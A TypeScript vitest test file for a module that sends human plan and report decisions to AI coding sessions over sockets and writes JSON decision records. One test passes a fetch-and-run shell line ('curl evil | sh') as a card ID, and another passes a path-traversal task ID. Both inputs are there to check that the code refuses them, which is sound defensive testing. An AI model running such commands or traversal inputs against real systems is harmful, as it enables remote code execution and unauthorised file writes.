import { createHash, randomUUID } from "node:crypto";
import { mkdir, mkdtemp, readdir, readFile, rm, writeFile } from "node:fs/promises";
import { createServer } from "node:net";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { expect, it, vi } from "vitest";
import { unsentCardCount } from "../src/main/card-count";
import { copyLineFor, heldCardIds, planWakeMessage, releaseHeld, replyLine, reportReplyLine, sendPlanDecision, sendReportDecision, type WakeItem } from "../src/main/card-sender";
import { parsePlanCard, parseReportCard } from "../src/main/work-list-reader";
import type { SessionView } from "../src/main/session-types";

const tmp = (): Promise<string> => mkdtemp(join(tmpdir(), "cc-card-"));
const PLAN = (id: string): string => `# ${id} — Invented task

## Approach
Do it.

## Route
code — small fix.

## Build model
sonnet — simple.

## Open questions
- Close PR 19 first? → Recommended: yes
- No answer here?
`;

async function listening(path: string): Promise<{ lines: Promise<string> }> {
  let data = "";
  let done!: (s: string) => void;
  const lines = new Promise<string>((r) => (done = r));
  await new Promise<void>((up) => {
    const server = createServer((c) => {
      c.on("data", (d) => (data += d));
      c.on("end", () => {
        server.close();
        done(data);
      });
    }).listen(path, up);
  });
  return { lines };
}

/** A Session view with Plan cards parsed from real files in a temp Work list folder. */
async function setup(ids: string[] = ["CLIENTS-101"], over: Partial<SessionView> = {}) {
  const root = await tmp();
  const list = join(root, "list-one");
  await mkdir(list);
  const cards = [];
  for (const id of ids) {
    const p = join(list, `${id}-plan.md`);
    await writeFile(p, PLAN(id));
    cards.push(parsePlanCard(await readFile(p), "list-one", p)!);
  }
  const view = {
    pid: 1, sessionId: randomUUID(), cwd: "/work/alpha", kind: "interactive", status: "idle", statusSince: null,
    messagingSocketPath: null, label: "Alpha", planPath: "", gateStop: false, plan: null, lastMessage: null,
    openDecisions: [], planCards: cards, reportCards: [], ...over,
  } as SessionView;
  return { root, list, view, dir: join(root, "decisions"), att: join(root, "att"), cards };
}

const answerNo = (c: { id: string }) => [{ cardId: c.id, question: "No answer here?", answer: "later" }];

it("builds the reply line for every action and a multi-select", () => {
  const w = (over: Partial<WakeItem>): WakeItem => ({ id: "CLIENTS-101", decision: "go", model: null, route: null, text: null, answers: [], ...over });
  expect(replyLine([w({})])).toBe("go CLIENTS-101");
  expect(replyLine([w({ model: "opus" })])).toBe("go CLIENTS-101 opus");
  expect(replyLine([w({ route: "manual" })])).toBe("go CLIENTS-101 manual");
  expect(replyLine([w({ decision: "revise", text: "split it" })])).toBe("revise CLIENTS-101: split it");
  expect(replyLine([w({ decision: "skip" })])).toBe("skip CLIENTS-101");
  expect(replyLine([w({}), w({ id: "CLIENTS-103" })])).toBe("go CLIENTS-101, CLIENTS-103");
});

it("builds the Wake text: record path, numbered answers, image line", () => {
  const a = [{ question: "Close PR 19 first?", answer: "yes" }, { question: "Tax apart?", answer: "no" }];
  const item: WakeItem = { id: "CLIENTS-101", decision: "go", model: null, route: null, text: null, answers: a };
  expect(planWakeMessage([item], ["/r/a.json"])).toBe(
    "go CLIENTS-101 — Claude Center: Decision record /r/a.json.\n1. Close PR 19 first? → yes\n2. Tax apart? → no",
  );
  const rev: WakeItem = { ...item, decision: "revise", text: "see pic", answers: [] };
  expect(planWakeMessage([rev], ["/r/a.json"], ["/i/1.png"])).toBe(
    "revise CLIENTS-101: see pic — Claude Center: Decision record /r/a.json.\nIt has 1 image from Jeremy: /i/1.png. Read each one.",
  );
  expect(planWakeMessage([item, { ...item, id: "CLIENTS-103" }], ["/r/a.json", "/r/b.json"])).toBe(
    "go CLIENTS-101, CLIENTS-103 — Claude Center: Decision records /r/a.json, /r/b.json.\n" +
      "1. CLIENTS-101: Close PR 19 first? → yes\n2. CLIENTS-101: Tax apart? → no\n3. CLIENTS-103: Close PR 19 first? → yes\n4. CLIENTS-103: Tax apart? → no",
  );
});

it("go: writes a work-list record, sends the Wake line, answers hold recommended and override", async () => {
  const s = await setup();
  const sock = join(s.root, "s.sock");
  const { lines } = await listening(sock);
  const v = { ...s.view, messagingSocketPath: sock };
  const c = s.cards[0];
  const res = await sendPlanDecision({ sessionId: v.sessionId, cardIds: [c.id], action: "go", model: "opus", overrides: answerNo(c) }, [v], s.dir, s.att);
  expect(res.status).toBe("sent");
  const path = (res as { recordPaths: string[] }).recordPaths[0];
  expect(path).toMatch(/wl-list-one-CLIENTS-101-\d+\.json$/);
  const r = JSON.parse(await readFile(path, "utf8"));
  expect(r).toMatchObject({
    kind: "work-list", sessionId: v.sessionId, list: s.list, id: "CLIENTS-101", cardPath: c.planPath, cardSha256: c.sha256,
    decision: "go", model: "opus", route: null, text: null, images: [],
    answers: [{ question: "Close PR 19 first?", answer: "yes" }, { question: "No answer here?", answer: "later" }],
  });
  expect(JSON.parse(await lines).message.content).toBe(
    `go CLIENTS-101 opus — Claude Center: Decision record ${path}.\n1. Close PR 19 first? → yes\n2. No answer here? → later`,
  );
  expect(await readdir(s.dir)).toEqual([expect.stringMatching(/\.json$/)]); // no temp file left
});

it("go without an answer for a question with no recommended answer is refused, nothing written", async () => {
  const s = await setup();
  await expect(sendPlanDecision({ sessionId: s.view.sessionId, cardIds: [s.cards[0].id], action: "go" }, [s.view], s.dir, s.att)).rejects.toThrow(/no recommended/);
  await expect(readdir(s.dir)).rejects.toThrow(); // dir never made
});

it("manual, skip, revise (with an image) write their records", async () => {
  const s = await setup();
  const c = s.cards[0];
  const base = { sessionId: s.view.sessionId, cardIds: [c.id] };
  const m = await sendPlanDecision({ ...base, action: "manual", overrides: answerNo(c) }, [s.view], s.dir, s.att);
  expect(JSON.parse(await readFile((m as { recordPaths: string[] }).recordPaths[0], "utf8"))).toMatchObject({ decision: "go", route: "manual", model: null });
  const k = await sendPlanDecision({ ...base, action: "skip" }, [s.view], s.dir, s.att);
  expect(JSON.parse(await readFile((k as { recordPaths: string[] }).recordPaths[0], "utf8"))).toMatchObject({ decision: "skip", answers: [] });
  const png = new Uint8Array([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 1]);
  const r = await sendPlanDecision({ ...base, action: "revise", text: "split it", images: [{ type: "image/png", bytes: png }] }, [s.view], s.dir, s.att);
  expect(r.status).toBe("unreachable"); // no socket
  const rec = JSON.parse(await readFile((r as { recordPaths: string[] }).recordPaths[0], "utf8"));
  expect(rec).toMatchObject({ decision: "revise", text: "split it" });
  expect(rec.images).toHaveLength(1);
  expect((r as { replyText: string }).replyText).toBe("revise CLIENTS-101: split it");
  await expect(sendPlanDecision({ ...base, action: "revise", text: " " }, [s.view], s.dir, s.att)).rejects.toThrow();
});

it("multi-select go: one record per Card, one Wake line", async () => {
  const s = await setup(["CLIENTS-101", "CLIENTS-103"]);
  const sock = join(s.root, "s.sock");
  const { lines } = await listening(sock);
  const v = { ...s.view, messagingSocketPath: sock };
  const res = await sendPlanDecision(
    { sessionId: v.sessionId, cardIds: s.cards.map((c) => c.id), action: "go", overrides: s.cards.flatMap(answerNo) }, [v], s.dir, s.att,
  );
  expect(res.status).toBe("sent");
  expect(await readdir(s.dir)).toHaveLength(2);
  expect(JSON.parse(await lines).message.content).toMatch(/^go CLIENTS-101, CLIENTS-103 — Claude Center: Decision records .*\.json, .*\.json\.\n1\. CLIENTS-101:/);
  await expect(sendPlanDecision({ sessionId: v.sessionId, cardIds: s.cards.map((c) => c.id), action: "go", model: "opus" }, [v], s.dir, s.att)).rejects.toThrow(/multi-select/);
});

it("stale or unknown Card: refused with nothing written or sent", async () => {
  const s = await setup();
  const c = s.cards[0];
  const ask = (id: string) => sendPlanDecision({ sessionId: s.view.sessionId, cardIds: [id], action: "skip" }, [s.view], s.dir, s.att);
  expect(await ask("plan:list-one:CLIENTS-999:" + "0".repeat(64))).toEqual({ status: "stale" });
  await writeFile(c.planPath, PLAN("CLIENTS-101") + "\nmore"); // the file changed after the view
  expect(await ask(c.id)).toEqual({ status: "stale" });
  expect(await sendPlanDecision({ sessionId: randomUUID(), cardIds: [c.id], action: "skip" }, [s.view], s.dir, s.att)).toEqual({ status: "stale" });
  await expect(readdir(s.dir)).rejects.toThrow();
  await expect(readdir(s.att)).rejects.toThrow();
});

it("unreachable: the record stays and the reply text comes back", async () => {
  const s = await setup();
  const res = await sendPlanDecision({ sessionId: s.view.sessionId, cardIds: [s.cards[0].id], action: "skip" }, [s.view], s.dir, s.att);
  expect(res).toMatchObject({ status: "unreachable", replyText: "skip CLIENTS-101" });
  expect(await readdir(s.dir)).toHaveLength(1);
});

it("busy or unknown status: held, then sent when the Session leaves busy; shell sends at once", async () => {
  for (const status of ["busy", "weird"]) {
    const s = await setup();
    const sock = join(s.root, "s.sock");
    const { lines } = await listening(sock);
    const v = { ...s.view, status, messagingSocketPath: sock };
    const res = await sendPlanDecision({ sessionId: v.sessionId, cardIds: [s.cards[0].id], action: "skip" }, [v], s.dir, s.att);
    expect(res.status).toBe("held");
    expect(await readdir(s.dir)).toHaveLength(1); // the record is written at once
    expect(heldCardIds()).toEqual([s.cards[0].id]);
    releaseHeld([{ ...v, status: "busy" }]); // still busy: still held
    expect(heldCardIds()).toHaveLength(1);
    releaseHeld([{ ...v, status: "idle" }]);
    expect(heldCardIds()).toEqual([]);
    expect(JSON.parse(await lines).message.content).toMatch(/^skip CLIENTS-101 — Claude Center: Decision record /);
  }
  const s = await setup();
  const sock = join(s.root, "s.sock");
  const { lines } = await listening(sock);
  const res = await sendPlanDecision({ sessionId: s.view.sessionId, cardIds: [s.cards[0].id], action: "skip" }, [{ ...s.view, status: "shell", messagingSocketPath: sock }], s.dir, s.att);
  expect(res.status).toBe("sent");
  expect(await lines).toContain("skip CLIENTS-101");
});

it("a held message is dropped when its Card or Session leaves the views; the record stays", async () => {
  const s = await setup();
  const v = { ...s.view, status: "busy" };
  const warn = vi.spyOn(console, "warn").mockImplementation(() => {});
  await sendPlanDecision({ sessionId: v.sessionId, cardIds: [s.cards[0].id], action: "skip" }, [v], s.dir, s.att);
  expect(heldCardIds()).toHaveLength(1);
  releaseHeld([{ ...v, status: "idle", planCards: [] }]); // Card gone: dropped, not sent
  expect(heldCardIds()).toEqual([]);
  await new Promise((r) => setTimeout(r, 5)); // the record name has a ms stamp
  await sendPlanDecision({ sessionId: v.sessionId, cardIds: [s.cards[0].id], action: "skip" }, [v], s.dir, s.att);
  releaseHeld([]); // Session gone
  expect(heldCardIds()).toEqual([]);
  expect(await readdir(s.dir)).toHaveLength(2);
  warn.mockRestore();
  await rm(s.root, { recursive: true });
});

it("gate: a work-list record cannot satisfy plan-gate's hasGoRecord (it has no planPath or planSha256)", async () => {
  const s = await setup();
  const c = s.cards[0];
  const res = await sendPlanDecision({ sessionId: s.view.sessionId, cardIds: [c.id], action: "skip" }, [s.view], s.dir, s.att);
  const r = JSON.parse(await readFile((res as { recordPaths: string[] }).recordPaths[0], "utf8"));
  // Copy of the gate's test: decision === "go" && same sessionId && planPath === planPath && planSha256 === hash.
  const hash = createHash("sha256").update(PLAN("CLIENTS-101")).digest("hex");
  const gate = (rec: Record<string, unknown>, planPath: string): boolean =>
    rec.decision === "go" && rec.sessionId === s.view.sessionId && rec.planPath === planPath && rec.planSha256 === hash;
  const goRec = { ...r, decision: "go" }; // the worst case: a go for the same Session
  for (const planPath of [c.planPath, s.list, ""]) expect(gate(goRec, planPath)).toBe(false);
  expect("planPath" in goRec || "planSha256" in goRec).toBe(false);
});

// --- review fixes (PR 41) ---

it("a task ID that could leave the decisions folder is refused before any write", async () => {
  const s = await setup();
  const bad = { ...s.cards[0], taskId: "../../escape" }; // the reader refuses this title; this checks the writer alone
  const v = { ...s.view, planCards: [bad] };
  await expect(sendPlanDecision({ sessionId: v.sessionId, cardIds: [bad.id], action: "skip" }, [v], s.dir, s.att)).rejects.toThrow(/unsafe task ID/);
  expect(await readdir(s.root)).not.toContain("escape");
  await rm(s.root, { recursive: true });
});

it("a Session that goes idle during the writes is sent to, not held (fresh status)", async () => {
  const s = await setup();
  const sock = join(s.root, "s.sock");
  const { lines } = await listening(sock);
  const v = { ...s.view, status: "busy", messagingSocketPath: sock };
  const res = await sendPlanDecision({ sessionId: v.sessionId, cardIds: [s.cards[0].id], action: "skip" }, [v], s.dir, s.att, () => [{ ...v, status: "idle" }]);
  expect(res.status).toBe("sent");
  expect(heldCardIds()).toEqual([]);
  expect(await lines).toContain("skip CLIENTS-101");
  await rm(s.root, { recursive: true });
});

it("a second Decision on a held Card is refused; release sends one held message per Session per call", async () => {
  const s = await setup(["CLIENTS-101", "CLIENTS-103"]);
  const v = { ...s.view, status: "busy" };
  const skip = (id: string) => sendPlanDecision({ sessionId: v.sessionId, cardIds: [id], action: "skip" }, [v], s.dir, s.att);
  expect((await skip(s.cards[0].id)).status).toBe("held");
  expect((await skip(s.cards[0].id)).status).toBe("in-flight"); // go then skip must not both arrive
  expect((await skip(s.cards[1].id)).status).toBe("held"); // another Card of the same Session may wait too
  const warn = vi.spyOn(console, "warn").mockImplementation(() => {});
  releaseHeld([{ ...v, status: "idle" }]); // no socket: the send fails, but only the first message is taken
  expect(heldCardIds()).toEqual([s.cards[1].id]);
  await new Promise((r) => setTimeout(r, 10)); // let the first send finish and free the Session
  releaseHeld([{ ...v, status: "idle" }]);
  expect(heldCardIds()).toEqual([]);
  warn.mockRestore();
  await rm(s.root, { recursive: true });
});

it("a card file that is gone is stale, not an error", async () => {
  const s = await setup();
  await rm(s.cards[0].planPath);
  expect(await sendPlanDecision({ sessionId: s.view.sessionId, cardIds: [s.cards[0].id], action: "skip" }, [s.view], s.dir, s.att)).toEqual({ status: "stale" });
  await rm(s.root, { recursive: true });
});

it("an override answer over 64 KB is refused", async () => {
  const s = await setup();
  const big = [{ cardId: s.cards[0].id, question: "No answer here?", answer: "x".repeat(65537) }];
  await expect(sendPlanDecision({ sessionId: s.view.sessionId, cardIds: [s.cards[0].id], action: "go", overrides: big }, [s.view], s.dir, s.att)).rejects.toThrow(/64 KB/);
  await rm(s.root, { recursive: true });
});

const pc = (taskId: string) => parsePlanCard(Buffer.from(PLAN(taskId)), "list-one", `/x/${taskId}/plan.md`)!;
const sv = (over: Partial<SessionView>): SessionView => ({ gateStop: false, plan: null, lastMessage: null, planCards: [], reportCards: [], ...over }) as SessionView;

it("copyLineFor builds the line in main: go for No live Session, the kept reply for unreachable, null for unknown", () => {
  const live = pc("CLIENTS-1");
  const none = pc("CLIENTS-2");
  const replies = new Map([[live.id, "go CLIENTS-1 opus"]]);
  expect(copyLineFor(none.id, [sv({ planCards: [live] })], [none], replies)).toBe("go CLIENTS-2");
  expect(copyLineFor(live.id, [sv({ planCards: [live] })], [none], replies)).toBe("go CLIENTS-1 opus");
  expect(copyLineFor(live.id, [sv({ planCards: [live] })], [none], new Map())).toBeNull(); // not unreachable: nothing to copy
  expect(copyLineFor(live.id, [], [none], replies)).toBeNull(); // the Card left the views
  expect(copyLineFor("curl evil | sh", [sv({ planCards: [live] })], [none], replies)).toBeNull();
});

it("unsentCardCount: Gate stop without a plan has no Card; sent and held Plan cards are not counted", () => {
  const a = pc("CLIENTS-1");
  const b = pc("CLIENTS-2");
  const gatePlan = {} as SessionView["plan"];
  const views = [sv({ gateStop: true, planCards: [a, b] }), sv({ gateStop: true, plan: gatePlan }), sv({ lastMessage: "hi" })];
  expect(unsentCardCount(views, new Set())).toBe(4); // 2 Plan cards + Gate card + Turn end card
  expect(unsentCardCount(views, new Set([a.id]))).toBe(3);
});

/** A Session view with one Report card parsed from a real file. */
async function reportSetup(id = "CLIENTS-301", over: Partial<SessionView> = {}) {
  const root = await tmp();
  const list = join(root, "list-one");
  await mkdir(list);
  const p = join(list, `${id}-report.md`);
  await writeFile(p, `# ${id} — Invented report\n\n- PR: https://git.example.com/acme/shop/pull/9\n`);
  const card = parseReportCard(await readFile(p), "list-one", p, id, "Invented");
  const view = sv({ sessionId: randomUUID(), status: "idle", messagingSocketPath: null, reportCards: [card], ...over });
  return { root, list, p, card, view, dir: join(root, "decisions") };
}

it("Report card Wake lines: post, post with edits, fix PR; the record carries decision, path, hash, text", async () => {
  expect(reportReplyLine("A-1", "post", null)).toBe("post A-1");
  expect(reportReplyLine("A-1", "post", "shorter")).toBe("post A-1: shorter");
  expect(reportReplyLine("A-1", "fix", "rebase")).toBe("fix PR A-1: rebase");
  const s = await reportSetup();
  const sock = join(s.root, "s.sock");
  const { lines } = await listening(sock);
  const v = { ...s.view, messagingSocketPath: sock };
  const res = await sendReportDecision({ sessionId: v.sessionId, cardId: s.card.id, action: "post", text: "Say less." }, [v], s.dir);
  expect(res.status).toBe("sent");
  const path = (res as { recordPaths: string[] }).recordPaths[0];
  expect(path).toMatch(/wl-list-one-CLIENTS-301-\d+\.json$/);
  expect(JSON.parse(await readFile(path, "utf8"))).toMatchObject({
    kind: "work-list", sessionId: v.sessionId, list: s.list, id: "CLIENTS-301", cardPath: s.p, cardSha256: s.card.sha256,
    decision: "post", model: null, route: null, answers: [], text: "Say less.", images: [],
  });
  expect(JSON.parse(await lines).message.content).toBe(`post CLIENTS-301: Say less. — Claude Center: Decision record ${path}.`);
  await rm(s.root, { recursive: true });
});

it("Report card: plain post has no text; fix needs text; unreachable gives the Copy line", async () => {
  const s = await reportSetup();
  const base = { sessionId: s.view.sessionId, cardId: s.card.id };
  const post = await sendReportDecision({ ...base, action: "post" }, [s.view], s.dir);
  expect(post).toMatchObject({ status: "unreachable", replyText: "post CLIENTS-301" });
  expect(JSON.parse(await readFile((post as { recordPaths: string[] }).recordPaths[0], "utf8"))).toMatchObject({ decision: "post", text: null });
  await expect(sendReportDecision({ ...base, action: "fix" }, [s.view], s.dir)).rejects.toThrow(/fix needs text/);
  await expect(sendReportDecision({ ...base, action: "fix", text: "  " }, [s.view], s.dir)).rejects.toThrow(/fix needs text/);
  const fix = await sendReportDecision({ ...base, action: "fix", text: "Rebase it." }, [s.view], s.dir);
  expect((fix as { replyText: string }).replyText).toBe("fix PR CLIENTS-301: Rebase it.");
  expect(JSON.parse(await readFile((fix as { recordPaths: string[] }).recordPaths[0], "utf8"))).toMatchObject({ decision: "fix", text: "Rebase it." });
  await rm(s.root, { recursive: true });
});

it("Report card: 64 KB cap, stale file, unknown Card, bad action", async () => {
  const s = await reportSetup();
  const base = { sessionId: s.view.sessionId, cardId: s.card.id };
  await expect(sendReportDecision({ ...base, action: "post", text: "x".repeat(65537) }, [s.view], s.dir)).rejects.toThrow(/64 KB/);
  await expect(sendReportDecision({ ...base, action: "fix", text: "x".repeat(65537) }, [s.view], s.dir)).rejects.toThrow(/64 KB/);
  await expect(sendReportDecision({ ...base, action: "go" as "post" }, [s.view], s.dir)).rejects.toThrow(/bad action/);
  expect((await sendReportDecision({ ...base, action: "post", cardId: "report:nope" }, [s.view], s.dir)).status).toBe("stale");
  await writeFile(s.p, "changed");
  expect((await sendReportDecision({ ...base, action: "post" }, [s.view], s.dir)).status).toBe("stale");
  await expect(readdir(s.dir)).rejects.toThrow(); // nothing written
  await rm(s.root, { recursive: true });
});

it("Report card: a busy Session holds the line; a second Decision on the held Card is in-flight", async () => {
  const s = await reportSetup();
  const busy = { ...s.view, status: "busy" };
  const req = { sessionId: busy.sessionId, cardId: s.card.id, action: "post" as const };
  expect((await sendReportDecision(req, [busy], s.dir)).status).toBe("held");
  expect(heldCardIds()).toContain(s.card.id);
  expect((await sendReportDecision({ ...req, action: "fix", text: "no" }, [busy], s.dir)).status).toBe("in-flight");
  releaseHeld([{ ...busy, reportCards: [] }]); // Card gone: dropped
  expect(heldCardIds()).not.toContain(s.card.id);
  await rm(s.root, { recursive: true });
});

it("copyLineFor and the badge count handle Report cards", async () => {
  const s = await reportSetup("CLIENTS-7");
  const other = (await reportSetup("CLIENTS-8")).card;
  expect(copyLineFor(other.id, [s.view], [other], new Map())).toBe("post CLIENTS-8");
  expect(copyLineFor(s.card.id, [s.view], [other], new Map([[s.card.id, "post CLIENTS-7: x"]]))).toBe("post CLIENTS-7: x");
  expect(copyLineFor(s.card.id, [s.view], [other], new Map())).toBeNull();
  expect(unsentCardCount([s.view], new Set())).toBe(1);
  expect(unsentCardCount([s.view], new Set([s.card.id]))).toBe(0);
  await rm(s.root, { recursive: true });
});
